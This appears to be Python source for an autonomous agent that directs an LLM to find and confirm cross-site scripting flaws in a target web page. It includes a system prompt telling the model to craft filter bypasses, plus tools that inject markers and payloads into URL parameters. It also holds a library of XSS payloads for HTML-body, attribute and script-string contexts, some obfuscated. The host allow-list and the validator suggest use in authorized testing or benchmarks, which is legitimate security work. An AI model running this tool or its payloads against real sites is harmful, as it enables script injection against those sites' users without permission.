#!/usr/bin/env python3
"""
xss_solver.py — LLM solver for a single XSS objective, XBOW pattern.

The LLM reasons; deterministic tools do the heavy lifting:
  fetch_page        — get HTML, enumerate forms/params/scripts (surface map)
  probe_reflection  — inject a unique marker; oracle reveals IF and WHERE
                      it reflects plus the surrounding context window
  test_payload      — inject a candidate payload; report verbatim/mangled/
                      encoded/blocked outcome (the filter oracle)
  compose_candidates— deterministic payload grammar for a described context
  submit_evidence   — hand claim to the INDEPENDENT validator; rejection
                      reasons are fed back into the loop

LLM earns its keep at the edges deterministic engines can't reach:
blind filters (no reflection signal), exotic contexts outside the case
library, DOM source->sink reasoning, multi-param flows.
"""

import json
import re
import sys
import os
import html
import urllib.parse
import urllib.request
import secrets

_HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(_HERE, "..", "broken_access_control", "idor"))
from llm_client import LLMClient  # noqa: E402
import xss_validator  # noqa: E402

MAX_ITER = 15

SYS = """You are an autonomous XSS solver. Objective: produce a CONFIRMED
reflected/stored XSS on the given parameter. You have deterministic tools —
you never send raw HTTP yourself, you pick actions as JSON:
{"action": "fetch_page"}
{"action": "probe_reflection", "param": "q"}
{"action": "test_payload", "param": "q", "payload": "<svg onload=alert(1)>"}
{"action": "compose_candidates", "context": "inside double-quoted attribute"}
{"action": "submit_evidence", "param": "q", "payload": "<svg onload=alert(1)>"}
{"action": "done", "reason": "..."}

Workflow: probe_reflection first — read WHERE the marker lands and which
characters survive. Then test payloads adapted to that context. When the
filter mangles or blocks, reason about the transform and craft a bypass
(this is where your knowledge beats a static payload list). Submit evidence
only when a payload reflected verbatim. If the validator rejects, read the
reason and adapt — do not resubmit the same thing.
JSON only, no prose."""


def extract_action(text: str):
    m = re.search(r"\{.*\}", text, re.S)
    if not m:
        return None
    try:
        return json.loads(m.group(0))
    except json.JSONDecodeError:
        return None


class SolverResult:
    def __init__(self):
        self.status = "exhausted"
        self.iterations = 0
        self.evidence = None
        self.attempts = []


class XssSolver:
    def __init__(self, objective: dict, llm: LLMClient, base_url: str,
                 allow_hosts: set[str] | None = None):
        self.obj = objective
        self.llm = llm
        self.base_url = base_url
        self.url = objective["url"]
        self.allowed = allow_hosts or {urllib.parse.urlsplit(base_url).hostname}
        self.history: list[dict] = [{"role": "system", "content": SYS}]
        self.result = SolverResult()
        self._marker = f"xssm{secrets.token_hex(3)}"
        self.attempts = []

    # ---------- deterministic tools ----------

    def _request(self, url: str, timeout: int = 15) -> tuple[int, str]:
        host = urllib.parse.urlsplit(url).hostname
        if host not in self.allowed:
            return -1, f"scope violation: {host}"
        req = urllib.request.Request(url, headers={"User-Agent": "xss-solver/1.0"})
        try:
            with urllib.request.urlopen(req, timeout=timeout) as r:
                return r.status, r.read().decode("utf-8", errors="replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", errors="replace")[:20000]

    def _inject(self, url: str, param: str, value: str) -> str:
        parts = urllib.parse.urlsplit(url)
        query = urllib.parse.parse_qsl(parts.query, keep_blank_values=True)
        out = [(k, value) if k == param else (k, v) for k, v in query]
        if not any(k == param for k, _ in out):
            out.append((param, value))
        return urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path,
                                        urllib.parse.urlencode(out), parts.fragment))

    def tool_fetch_page(self) -> str:
        status, body = self._request(self.url)
        params = [k for k, _ in urllib.parse.parse_qsl(urllib.parse.urlsplit(self.url).query)]
        forms = re.findall(r"<form[^>]*>.*?</form>", body, re.S | re.I)
        inputs = re.findall(r'(?:name|id)=["\']([^"\']+)["\']', body)
        return json.dumps({
            "status": status,
            "url_params": params,
            "form_count": len(forms),
            "input_names": sorted(set(inputs))[:30],
            "html_len": len(body),
            "snippet": body[:1500],
        })

    def tool_probe_reflection(self, param: str) -> str:
        marker = f"{self._marker}<>'\"/="
        probe_url = self._inject(self.url, param, marker)
        status, body = self._request(probe_url)
        idx = body.find(self._marker)
        if idx == -1:
            return json.dumps({"param": param, "reflected": False, "status": status,
                               "note": "marker absent — blind/no reflection"})
        span = body[idx: idx + len(marker) + 40]
        survived = [c for c in "<>'\"/=" if c in span]
        encoded = [raw for raw, enc in xss_validator.ENCODED_FORMS if enc in span]
        ctx = body[max(0, idx - 120): idx].strip()[-120:]
        return json.dumps({
            "param": param, "reflected": True, "status": status,
            "survived_chars": survived, "encoded_chars": encoded,
            "context_before": ctx,
        })

    def tool_test_payload(self, param: str, payload: str) -> str:
        probe_url = self._inject(self.url, param, payload)
        status, body = self._request(probe_url)
        outcome = "verbatim" if body.find(payload) != -1 else \
                  "html-encoded" if html.escape(payload) in body else \
                  "mangled" if payload[:8] in body else "absent"
        self.attempts.append({"payload": payload, "outcome": outcome, "http": status})
        idx = body.find(payload)
        if idx != -1:
            return json.dumps({"outcome": "verbatim", "status": status,
                               "position": idx,
                               "around": body[max(0, idx - 80): idx + len(payload) + 40]})
        if html.escape(payload) in body:
            return json.dumps({"outcome": "html-encoded", "status": status})
        core = payload[:8]
        if core in body:
            i2 = body.find(core)
            return json.dumps({"outcome": "mangled", "status": status,
                               "reflected_as": body[i2: i2 + len(payload) + 30]})
        return json.dumps({"outcome": "absent", "status": status,
                           "note": "payload dropped entirely — blind filter"})

    def tool_compose_candidates(self, context: str) -> str:
        lib = {
            "html body": ["<svg onload=alert(1)>", "<img src=x onerror=alert(1)>", "<details open ontoggle=alert(1)>"],
            "attribute": ['" autofocus onfocus=alert(1) x="', "' autofocus onfocus=alert(1) x='", "javascript:alert(1)"],
            "js string": ["';alert(1);//", '";alert(1);//', "</script><svg onload=alert(1)>"],
            "encoded": ["<img src=x onerror=&#97;lert(1)>", "<svg/onload=alert(1)>", "<ScRiPt>alert(1)</ScRiPt>"],
        }
        ctx = context.lower()
        picked = []
        for key, cands in lib.items():
            if key.split()[0] in ctx:
                picked += cands
        if not picked:
            picked = lib["html body"]
        return json.dumps({"candidates": picked[:8]})

    def tool_submit(self, param: str, payload: str) -> tuple[str, bool]:
        ev = {"url": self.url, "param": param, "payload": payload}
        verdict = xss_validator.validate_xss(ev)
        if verdict["verdict"] == "confirmed":
            self.result.status = "confirmed"
            self.result.evidence = {**ev, "proof_level": verdict["level"],
                                    "reason": verdict["reason"],
                                    "poc": verdict.get("poc_url")}
            return json.dumps({"validator": "CONFIRMED", "detail": verdict["reason"]}), True
        return json.dumps({"validator": verdict["verdict"], "reason": verdict["reason"]}), False

    # ---------- loop ----------

    def _dispatch(self, act: dict) -> tuple[str, bool]:
        a = act.get("action")
        if a == "fetch_page":
            return self.tool_fetch_page(), False
        if a == "probe_reflection":
            return self.tool_probe_reflection(act.get("param", "")), False
        if a == "test_payload":
            return self.tool_test_payload(act.get("param", ""), act.get("payload", "")), False
        if a == "compose_candidates":
            return self.tool_compose_candidates(act.get("context", "")), False
        if a == "submit_evidence":
            return self.tool_submit(act.get("param", ""), act.get("payload", ""))
        if a == "done":
            return json.dumps({"note": "solver gave up"}), True
        return json.dumps({"error": f"unknown action {a}"}), False

    def run(self) -> SolverResult:
        self.result.attempts = self.attempts
        brief = (f"Target URL: {self.url}\nObjective: {self.obj.get('kind', 'xss')} — "
                 "find a confirmed XSS. Start by understanding the surface.")
        if self.obj.get("seed_knowledge"):
            brief += (f"\n\nKnowledge from the deterministic pre-pass (use it, do not redo it): "
                      f"{self.obj['seed_knowledge']}")
        self.history.append({"role": "user", "content": brief})
        for i in range(1, MAX_ITER + 1):
            self.result.iterations = i
            reply = self.llm.chat_messages(self.history)
            act = extract_action(reply)
            if not act:
                self.history.append({"role": "user", "content": "Reply with one JSON action only."})
                continue
            obs, done = self._dispatch(act)
            self.history.append({"role": "assistant", "content": reply})
            self.history.append({"role": "user", "content": f"TOOL_RESULT: {obs}"})
            if done:
                break
        return self.result
